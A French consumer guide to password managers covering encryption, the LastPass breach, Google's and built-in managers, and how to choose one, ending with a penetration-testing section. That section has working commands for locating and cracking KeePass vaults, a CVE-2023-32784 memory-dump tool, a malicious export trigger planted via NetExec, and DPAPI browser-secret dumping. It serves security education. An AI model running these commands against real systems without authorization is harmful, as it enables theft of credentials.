---
title: "Gestionnaire de mot de passe : fonctionnement et sécurité"
description: "Gestionnaire de mot de passe : ce qu'il est, comment il marche, s'il est sûr et comment choisir le vôtre. Puis les vraies attaques, de KeePass à Chrome."
image: /password-manager.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags: []
slug: gestionnaire-de-mot-de-passe
keyword: gestionnaire de mot de passe
ai_label: translated
---
Un **gestionnaire de mot de passe** (ou *password manager*) est un programme qui garde tous vos mots de passe dans un coffre chiffré, en crée de nouveaux et les saisit à votre place sur les sites. Vous ne retenez qu'un seul mot de passe, le principal, et chaque compte en a un long et différent. Il est sûr pour presque tout le monde, et bien mieux que de réutiliser le même mot de passe partout. Il a toutefois un point faible évident : qui obtient le coffre ouvert obtient tout. Voici comment il fonctionne, comment le choisir et où trouver celui de Google. Puis la partie qu'on oublie souvent : comment il est attaqué lors d'un test d'intrusion (une attaque simulée et autorisée) et ce que cela change pour vous.

## Qu'est-ce qu'un gestionnaire de mot de passe et comment fonctionne-t-il ?

Imaginez un coffre-fort avec une fiche par site : adresse, identifiant, mot de passe. Le coffre s'appelle *vault* (coffre) et c'est un fichier chiffré. On ne l'ouvre qu'avec le **mot de passe principal**, aussi appelé *master password*.

Le mot de passe principal n'est pas utilisé tel quel. Une fonction volontairement lente, appelée KDF (fonction de dérivation de clé), la transforme en la clé qui ouvre le coffre. Pour vous, l'attente ne dure qu'un instant. Pour celui qui essaie des millions de mots de passe, cet instant se répète à chaque tentative.

![Ce qui se passe quand vous entrez sur un site](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDYwOCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtWb3VzIHwgR2VzdGlvbm5haXJlIGRlIG1vdCBkZSBwYXNzZSB8IFNpdGUmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgTW90IGRlIHBhc3NlIHByaW5jaXBhbCBvdSBlbXByZWludGUmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgQ29mZnJlIG91dmVydCBzdXIgdm90cmUgYXBwYXJlaWwmcXVvdDssICZxdW90OzEgJmd0OyAzIHwgT3V2cmlyIGxhIHBhZ2UgZGUgY29ubmV4aW9uJnF1b3Q7LCAmcXVvdDsyICZndDsgMyB8IEFkcmVzc2UgaWRlbnRpcXVlIDogcmVtcGxpdCBsZSBtb3QgZGUgcGFzc2UmcXVvdDssICZxdW90OyEgMyAmZ3Q7IDIgfCBBZHJlc3NlIGRpZmbDqXJlbnRlIDogYXVjdW5lIHByb3Bvc2l0aW9uJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjYwOCIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTI1IiB4Mj0iMTAxLjMzMyIgeTI9IjU5NiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMjUiIHgyPSIyODAiIHkyPSI1OTYiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjEyNSIgeDI9IjQ1OC42NjciIHkyPSI1OTYiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSI0OS44MTczIiB5PSIxMzkiIHdpZHRoPSIyODEuNjk5IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjE2MSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gTW90IGRlIHBhc3NlIHByaW5jaXBhbCBvdTwvdGV4dD4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPmVtcHJlaW50ZTwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjIxMSIgeDI9IjI3NiIgeTI9IjIxMSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iNTkuNDQ3MyIgeT0iMjM1IiB3aWR0aD0iMjYyLjQzOSIgaGVpZ2h0PSI1OCIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIyNTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIENvZmZyZSBvdXZlcnQgc3VyIHZvdHJlPC90ZXh0PgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjI4MCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+YXBwYXJlaWw8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjMwNyIgeDI9IjEwNS4zMzMiIHkyPSIzMDciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjEyNy4yMDkiIHk9IjMzMSIgd2lkdGg9IjMwNS41ODEiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzNTMiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIE91dnJpciBsYSBwYWdlIGRlIGNvbm5leGlvbjwvdGV4dD4KICA8bGluZSB4MT0iMTAxLjMzMyIgeTE9IjM4MCIgeDI9IjQ1NC42NjciIHkyPSIzODAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwOS45OTQiIHk9IjQwNCIgd2lkdGg9IjMxOC42NzgiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iNDI2IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiBBZHJlc3NlIGlkZW50aXF1ZSA6IHJlbXBsaXQgbGU8L3RleHQ+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iNDQ5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj5tb3QgZGUgcGFzc2U8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjQ3NiIgeDI9IjQ1NC42NjciIHkyPSI0NzYiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI1NC4yOTIiIHk9IjUwMCIgd2lkdGg9IjIzMC4wODIiIGhlaWdodD0iNTgiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iNTIyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj41LiBBZHJlc3NlIGRpZmbDqXJlbnRlIDo8L3RleHQ+CiAgPHRleHQgeD0iMzY5LjMzMyIgeT0iNTQ1IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj5hdWN1bmUgcHJvcG9zaXRpb248L3RleHQ+CiAgPGxpbmUgeDE9IjQ1OC42NjciIHkxPSI1NzIiIHgyPSIyODQiIHkyPSI1NzIiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iMTAxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIxMDEuMzMzIiB5PSI4MS41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5Wb3VzPC90ZXh0PgogIDxyZWN0IHg9IjE5OC42NjciIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSIxMDEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+R2VzdGlvbm5haXJlPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iODEuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+ZGUgbW90IGRlPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMTA2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPnBhc3NlPC90ZXh0PgogIDxyZWN0IHg9IjM3Ny4zMzMiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSIxMDEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjgxLjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPlNpdGU8L3RleHQ+Cjwvc3ZnPgo=)

La dernière étape compte autant que le chiffrement. Le programme compare l'adresse réelle de la page avec celle enregistrée. Si vous êtes tombé sur une copie bien faite, vous pouvez vous laisser prendre, alors que lui ne propose généralement rien. Ce silence est un avertissement : ne recopiez pas le mot de passe à la main.

Outre les mots de passe, il peut conserver des [passkeys](/fr/articles/passkey/) (clés d'accès qui remplacent le mot de passe), des cartes, des notes et des codes de vérification.

## Un gestionnaire de mot de passe est-il sûr ?

Oui, pour la plupart des gens. Le centre britannique de cybersécurité, le NCSC, les recommande et reconnaît aussi leurs défauts : ce sont une cible attractive, ils ont déjà été attaqués avec succès et cela se reproduira.

La bonne comparaison n'est pas avec la perfection, mais avec ce que vous faites aujourd'hui :

| Situation | Sans gestionnaire de mot de passe | Avec gestionnaire de mot de passe |
| --- | --- | --- |
| Un site où vous êtes inscrit est piraté | Si vous avez réutilisé le mot de passe, on teste la même paire partout | Vous changez un seul mot de passe |
| Vous arrivez sur une fausse page de connexion | C'est à vous de juger, à l'œil | Il ne propose pas le mot de passe, car l'adresse est différente |
| Un malware tourne sur votre ordinateur | Il vole ce que vous tapez et ce que le navigateur enregistre | Il peut tout voler quand le coffre est ouvert |
| Vous oubliez le mot de passe | Vous le réinitialisez site par site | S'il s'agit du mot de passe principal, vous risquez de perdre le coffre |

La première ligne est la raison de l'utiliser. Tester les mots de passe volés sur d'autres sites s'appelle le credential stuffing et c'est l'une des attaques les moins coûteuses qui existent. Pour savoir si les vôtres circulent déjà, il y a [Have I Been Pwned](/fr/articles/have-i-been-pwned/).

La troisième ligne est la vraie limite. Aucun gestionnaire de mot de passe ne vous protège sur un ordinateur déjà infecté.

### Le vol des coffres de LastPass en 2022

C'est le cas à connaître avant de choisir. Le 25 août 2022, LastPass a signalé une intrusion dans son environnement de développement. Le 30 novembre, il en a signalé une seconde, bien plus grave : les voleurs avaient pris des copies chiffrées des coffres de certains clients et d'autres données personnelles.

Un coffre chiffré volé ne s'ouvre pas tout seul, mais on peut l'attaquer **sans limite de tentatives et sans que personne ne s'en aperçoive**. Selon les chercheurs cités par KrebsOnSecurity, de nombreuses victimes des vols de cryptomonnaies qui ont suivi avaient trois points communs :

- un mot de passe principal faible ;
- un compte ancien, protégé par moins d'itérations (les tours de la fonction lente) ;
- la phrase de récupération du portefeuille enregistrée dans les notes.

En mars 2025, des enquêteurs fédéraux américains ont écrit dans un acte judiciaire être parvenus à la même conclusion, pour un vol de 150 millions de dollars. LastPass a répondu ne pas avoir de preuves définitives de ce lien.

La leçon vaut pour n'importe quel produit : le coffre peut fuiter, donc **le mot de passe principal doit tenir seul**.

### Que faire si j'oublie le mot de passe principal ?

Cela dépend du produit. Là où vous seul détenez la clé, le support ne peut pas rouvrir le coffre. Avant de le remplir, cherchez l'option « récupération » et préparez ce qu'elle propose : code de récupération, contact d'urgence, feuille imprimée. Gardez-la dans un endroit fermé à clé, loin de l'ordinateur.

## Gestionnaire de mot de passe Google : ce que c'est et où le trouver

C'est le **gestionnaire de mot de passe Google**, déjà intégré à Chrome et Android. Rien à installer : si Chrome vous a demandé « Voulez-vous enregistrer le mot de passe ? » et que vous avez dit oui, vous l'utilisez déjà.

| Où vous êtes | Comment l'ouvrir |
| --- | --- |
| Depuis n'importe quel navigateur | Allez sur `passwords.google.com` et connectez-vous à votre compte |
| Chrome sur ordinateur | Tapez `chrome://password-manager/settings` dans la barre d'adresse |
| Chrome sur ordinateur, via le menu | Plus, puis **Mots de passe et saisie automatique**, puis **Gestionnaire de mots de passe de Google** |
| Android | Paramètres, Google, puis l'entrée du gestionnaire de mots de passe. Le chemin varie selon la marque |

Vous y voyez les mots de passe enregistrés, vous les modifiez, les exportez et lancez le **Check-up Mots de passe**, qui signale ceux présents dans une fuite.

### Le gestionnaire de mot de passe Google est-il sûr ?

Les mots de passe sont chiffrés en transit et sur les serveurs. En mode normal, toutefois, la clé se trouve dans votre compte Google : c'est Google qui l'utilise lorsque vous avez besoin des mots de passe. Quiconque entre dans votre compte peut accéder à tout.

Deux réglages changent la donne :

1. **Validation en deux étapes** sur le compte Google, de préférence avec une passkey ou une clé physique.
2. **Chiffrement sur l'appareil** (on-device), dans les réglages du gestionnaire. La clé reste entre vos mains et Google ne peut pas lire les mots de passe. Attention : une fois activé, [il n'est plus possible de le désactiver](https://support.google.com/accounts/answer/11350823?hl=fr) et, si vous perdez la clé, vous pouvez aussi perdre les mots de passe.

### À quoi sert le code PIN du gestionnaire de mots de passe de Google ?

Chrome le fait créer lorsque vous enregistrez la première passkey sur un ordinateur ou un iPhone. Il sert à utiliser les passkeys sur un nouvel appareil et à prouver que c'est bien vous. Ce n'est ni le code PIN de la SIM, ni le mot de passe de Google.

Si vous l'avez oublié, ouvrez Chrome sur un appareil où vous avez déjà utilisé le gestionnaire, allez dans ses réglages et choisissez **Modifier le code PIN du gestionnaire de mots de passe Google**. Personne ne peut vous donner l'ancien. Si vous ne retrouvez le code PIN sur aucun appareil, il ne reste que la suppression des passkeys, à recréer ensuite site par site.

## Gestionnaire de mot de passe sur iPhone, Android et Windows

Chaque système en a déjà un. Pour commencer, cela suffit, à condition que le téléphone ait un verrouillage d'écran sérieux.

- **iPhone, iPad et Mac** : depuis iOS 18 et macOS Sequoia, il y a l'app **Mots de passe**. Elle gère mots de passe, passkeys, Wi-Fi et codes de vérification, et les synchronise d'un appareil à l'autre avec le trousseau iCloud. Sur PC, vous y accédez avec iCloud pour Windows.
- **Android** : il y a le gestionnaire de Google. Sur les téléphones Galaxy, vous trouvez aussi **Samsung Pass**, qui se déverrouille par biométrie.
- **Windows** : Microsoft Password Manager est intégré à Edge et utilise votre compte Microsoft.

Si vous avez un iPhone et un PC Windows, ou si vous utilisez des navigateurs différents, un programme séparé qui fonctionne partout est préférable.

## Comment choisir le meilleur gestionnaire de mot de passe pour vous

Nous ne publions pas de classement du meilleur gestionnaire de mot de passe : nous n'avons pas testé tous les produits, et une liste de « meilleurs » sans preuves serait de la publicité. Il existe toutefois trois familles, et celle qui vous convient se repère vite.

| Type | Exemples | Convient si | Point faible |
| --- | --- | --- | --- |
| Dans le navigateur ou le système | Google, Apple, Microsoft | Vous voulez démarrer tout de suite et rester dans un seul écosystème | Tout dépend de ce compte |
| Séparé, avec coffre en ligne | Bitwarden, 1Password, Proton Pass, Keeper, NordPass | Vous utilisez plusieurs appareils ou partagez avec famille et collègues | Le coffre est sur les serveurs d'une entreprise, qui peut être piratée |
| Fichier sur votre appareil | KeePassXC, KeePass | Vous voulez un contrôle total | Les copies et la synchronisation sont à votre charge |

Posez ensuite ces questions au site du fabricant. Si une réponse est introuvable, c'est déjà une information :

1. Le chiffrement a-t-il lieu sur mon appareil, et l'entreprise **ne peut-elle pas** lire le coffre ?
2. Les adresses des sites et les notes sont-elles aussi chiffrées, ou seulement les mots de passe ?
3. Quelle KDF utilise-t-il, et avec quelles valeurs ? **Argon2id** ou PBKDF2 avec des centaines de milliers d'itérations sont de bonnes réponses. Les anciens comptes sont-ils mis à jour ?
4. Propose-t-il la validation en deux étapes avec passkey ou clé physique ?
5. Y a-t-il des audits de sécurité externes publiés en intégralité ?
6. Puis-je tout exporter et partir ?
7. Comment le fabricant a-t-il présenté son dernier incident ? Les dates et les détails valent plus que le logo « sécurisé ».

Les mêmes questions valent pour Norton, Kaspersky, Avira et Bitdefender. Le fait qu'il soit inclus dans l'antivirus est pratique, mais ce n'est pas une preuve de sécurité.

### Gestionnaire de mot de passe gratuit : lesquels choisir ?

Gratuit ne veut pas dire moins bon. **KeePassXC** et **KeePass** sont gratuits et à code ouvert. Les gestionnaires de Google, Apple et Microsoft ne demandent pas d'abonnement. Plusieurs services en ligne, dont **Bitwarden**, proposent une offre gratuite : vérifiez sur le site si elle limite le nombre d'appareils.

Téléchargez toujours depuis le site du fabricant ou la boutique officielle, en tapant vous-même l'adresse. Un faux gestionnaire de mot de passe est le moyen le plus simple de se faire remettre tous ses mots de passe d'un coup.

### Quel gestionnaire de mot de passe est certifié par l'ANSSI ?

**KeePassXC**, dans sa version 2.7.9, a obtenu le visa de sécurité de l'ANSSI avec la certification de premier niveau, la CSPN. Le projet lui-même [l'a annoncé](https://keepassxc.org/blog/) le 24 novembre 2025.

Le visa vaut pour la version examinée, pas pour toutes les suivantes. Avant de choisir un produit « certifié », vérifiez sur le site de l'ANSSI le nom, la version et la date.

## Comment on attaque un gestionnaire de mot de passe lors d'un test d'intrusion

Presque jamais on ne casse le chiffrement. On cherche un coffre oublié, un mot de passe principal faible ou un programme déjà ouvert. Tout ce qui suit ne se fait que sur vos propres systèmes ou avec une autorisation écrite.

| Ce que j'ai entre les mains | Voie | Ce que j'obtiens |
| --- | --- | --- |
| Seulement le fichier `.kdbx` | keepass2john, puis John ou Hashcat | Le mot de passe principal, s'il est faible |
| Un dump mémoire avec une ancienne version de KeePass | CVE-2023-32784 | Le mot de passe principal, sauf le premier caractère |
| Écriture dans le profil de l'utilisateur | Déclencheurs de KeePass avant la 2.54 | Export en clair à la prochaine ouverture |
| Une session de l'utilisateur sous Windows | Navigateur et DPAPI | Mots de passe et cookies enregistrés dans le navigateur |
| Seulement l'adresse e-mail | Hameçonnage | Mot de passe principal et session |

Dans le catalogue MITRE ATT&CK, c'est la technique **T1555.005**, celle des navigateurs est T1555.003.

### Trouver les coffres KeePass

KeePass est le cas typique en entreprise, car le coffre est un fichier ordinaire : il finit dans des dossiers partagés, des sauvegardes et des pièces jointes.

```bash
# Linux ou un partage monté : coffres et fichiers clés
find /mnt/share -type f \( -iname '*.kdbx' -o -iname '*.kdb' -o -iname '*.keyx' -o -iname '*.key' \) 2>/dev/null
```

```powershell
# Windows : coffres, fichiers clés et configuration dans les dossiers des utilisateurs
Get-ChildItem C:\Users -Recurse -Force -Include *.kdbx,*.kdb,*.keyx,KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-Object FullName, LastWriteTime
```

Regardez surtout `KeePass.config.xml`, dans `AppData\Roaming\KeePass` : il garde la trace des derniers coffres ouverts et du fichier clé associé. Il vous indique où chercher, même quand le coffre se trouve sur un serveur.

Avec un compte administrateur sur la machine, NetExec fait la même recherche à distance :

```bash
# Cherche le processus KeePass.exe et les fichiers liés
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_discover
```

Une date de modification récente signifie que le coffre est utilisé. Un fichier dormant depuis des années peut contenir des mots de passe jamais changés : il faut donc le contrôler aussi.

### Craquer un fichier KeePass avec keepass2john et Hashcat

Le coffre contient ce qu'il faut pour vérifier un mot de passe. `keepass2john`, inclus dans la version Jumbo de John the Ripper, l'extrait en une ligne :

```bash
# Du coffre à la ligne à craquer
keepass2john Vault.kdbx > vault.hash
# Si vous avez aussi trouvé le fichier clé, ajoutez-le
keepass2john -k secret.keyx Vault.kdbx > vault.hash
# Premier essai avec une liste de mots
john --format=KeePass --wordlist=words.txt vault.hash
# Affiche le résultat
john --show vault.hash
```

Nous avons créé un coffre de test avec KeePassXC et le mot de passe `autumn2024`. John l'a trouvé tout de suite :

```text
Loaded 1 password hash (KeePass [AES/Argon2 512/512 AVX512F])
Cost 1 (t (rounds)) is 1000000 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 3 for all loaded hashes
autumn2024       (Vault)
```

La ligne qui compte est `Cost 4`. Elle indique quelle KDF protège le coffre, et c'est de là que dépend l'outil :

| Début de la ligne | Format | Hashcat |
| --- | --- | --- |
| `$keepass$*2*` | KDBX 3, KDF basée sur AES | Type 13400 |
| `$keepass$*4*` avec Argon2 | KDBX 4 | Type 34300, dans les versions récentes |
| `$keepass$*4*` avec AES | KDBX 4 | Type 34301, dans les versions récentes |

```bash
# KDBX 3 avec une liste ; --username saute le nom mis par keepass2john
hashcat -m 13400 --username vault.hash words.txt
# Mot suivi d'une année : essaie autumn2020, autumn2021 et ainsi de suite
hashcat -m 13400 --username vault.hash -a 6 base.txt '202?d'
```

La seconde commande a trouvé `autumn2024` à partir d'un fichier de deux seuls mots. Une saison plus une année n'est pas un mot de passe principal, même s'il fait dix caractères. Les listes, règles et masques sont expliqués dans le [guide Hashcat](/fr/articles/hashcat/).

Ce qui peut mal tourner :

- **`Salt-value exception`** dans Hashcat : la 6.2.6 répond ainsi à un coffre KDBX 4 avec Argon2. Il faut une version plus récente, ou John, qui dans notre test l'a ouvert.
- Aucun résultat même avec le bon mot de passe : le coffre utilise un fichier clé. Sans `-k`, notre test a échoué ; avec le fichier clé, il a réussi.
- **`john`** ne connaît pas le format KeePass : vous avez la version de base de la distribution, il faut la Jumbo.

### Lire le mot de passe principal en mémoire avec CVE-2023-32784

KeePass 2 jusqu'à la 2.53.1 laissait en mémoire un fragment de texte pour chaque caractère tapé dans le champ du mot de passe. Qui dispose d'un dump (une copie de la mémoire) reconstruit le mot de passe principal, sauf le premier caractère. Cela fonctionne même avec le coffre verrouillé et, parfois, après la fermeture du programme. Conviennent le dump du processus, `pagefile.sys`, `hiberfil.sys` ou la RAM entière.

```powershell
# Il faut .NET ; le dump du processus se crée aussi depuis le Gestionnaire des tâches
git clone https://github.com/vdohney/keepass-password-dumper
cd keepass-password-dumper
dotnet run C:\Lab\KeePass.DMP
```

Dans le résultat, regardez les caractères proposés pour chaque position : s'il y en a plus d'un, l'utilisateur a tapé plusieurs mots de passe. Le premier caractère se teste à la main. Cela ne marche pas si le mot de passe a été collé, et KeePassXC n'est pas concerné, car c'est un programme différent. Le défaut est corrigé à partir de la version 2.54. Pour obtenir et lire une image de la RAM, il y a le guide Volatility 3.

### Abuser des déclencheurs de KeePass

Les *déclencheurs* sont des automatismes : « quand j'ouvre le coffre, fais ceci ». Avant la 2.54, ils se trouvaient dans la configuration de l'utilisateur. Quiconque pouvait écrire ce fichier ajoutait un déclencheur qui exporte tout en clair à la prochaine ouverture, sans connaître le mot de passe. Il s'agit de CVE-2023-24055, que le fabricant conteste : selon lui, celui qui peut déjà écrire dans ce profil a de toute façon gagné.

```bash
# Le chemin vient de keepass_discover ; CHECK indique s'il existe déjà un déclencheur malveillant
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CHECK KEEPASS_CONFIG_PATH="$CONFIG"
# Insère le déclencheur d'export, uniquement si la mission le prévoit
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=ADD KEEPASS_CONFIG_PATH="$CONFIG"
# Retire le déclencheur et supprime le fichier exporté
nxc smb "$TARGET" -u "$USER" -p "$PASS" -M keepass_trigger -o ACTION=CLEAN KEEPASS_CONFIG_PATH="$CONFIG"
```

L'export est un fichier `export.xml` contenant tous les mots de passe de l'entreprise en clair, généralement dans `C:\Users\Public`. Ne le laissez pas traîner, même une minute : convenez d'abord de son emplacement et terminez toujours par `CLEAN`.

À partir de la 2.54, les déclencheurs ne comptent que s'ils se trouvent dans le fichier de configuration imposé par l'administrateur. Si l'utilisateur ne peut pas écrire dans le dossier du programme, cette voie est fermée.

### Mots de passe enregistrés dans le navigateur et DPAPI

Sous Windows, les navigateurs basés sur Chromium protègent les mots de passe avec DPAPI, le service Windows qui chiffre les secrets avec la clé de l'utilisateur. La limite est inscrite dans sa logique : un programme lancé **par cet utilisateur** peut demander à Windows de les déchiffrer.

```bash
# Secrets protégés par DPAPI sur une machine distante, navigateurs compris
nxc smb "$TARGET" -u "$USER" -p "$PASS" --dpapi
```

Il faut les droits d'administrateur local. Dans le résultat, cherchez d'abord les accès VPN, la messagerie et les panneaux d'administration. Depuis la session de l'utilisateur, le même travail se fait avec SharpDPAPI et son SharpChrome.

Depuis Chrome 127, il existe une protection supplémentaire, **App-Bound Encryption** : un service doté de privilèges système contrôle quel programme demande la donnée. Elle a commencé avec les cookies. Elle ne rend pas le vol impossible, mais oblige le malware à obtenir des privilèges élevés ou à s'injecter dans Chrome, donc à se faire remarquer.

### Infostealer : le vol le plus courant

Un *infostealer* est un malware qui, en quelques secondes, collecte les mots de passe du navigateur, les cookies, les portefeuilles et les fichiers intéressants, puis les envoie à celui qui le contrôle. Il arrive avec des logiciels piratés, de fausses mises à jour et des pages qui vous demandent de coller une commande.

Avec un gestionnaire de mot de passe séparé et **verrouillé**, il ne trouve qu'un coffre chiffré. Avec le coffre ouvert, ou avec un keylogger qui enregistre le mot de passe principal, la protection tombe. D'où l'importance du verrouillage automatique, autant que celle du chiffrement. Et les cookies volés ouvrent les comptes sans rien demander. Après une infection, il faut aussi fermer les sessions.

### Hameçonnage du mot de passe principal

Une page imite la connexion au service et demande le mot de passe principal et le code. L'appât est presque toujours une alerte : « coffre piraté, vérifiez tout de suite ». Avec un [proxy](/fr/articles/proxy/) comme Evilginx, l'attaquant transmet les données au vrai site et garde la session, même avec le code à six chiffres.

Lors d'un test autorisé, on mesure combien de personnes signalent le message, et les mots de passe saisis ne sont pas conservés. Pour se défendre, une règle suffit : le mot de passe principal ne se saisit que dans l'application ou l'extension, jamais dans une page ouverte depuis un lien. Passkeys et clés physiques arrêtent cette attaque, car elles sont liées à la vraie adresse. Les autres schémas sont dans le guide sur l'hameçonnage (phishing).

### Clickjacking des extensions

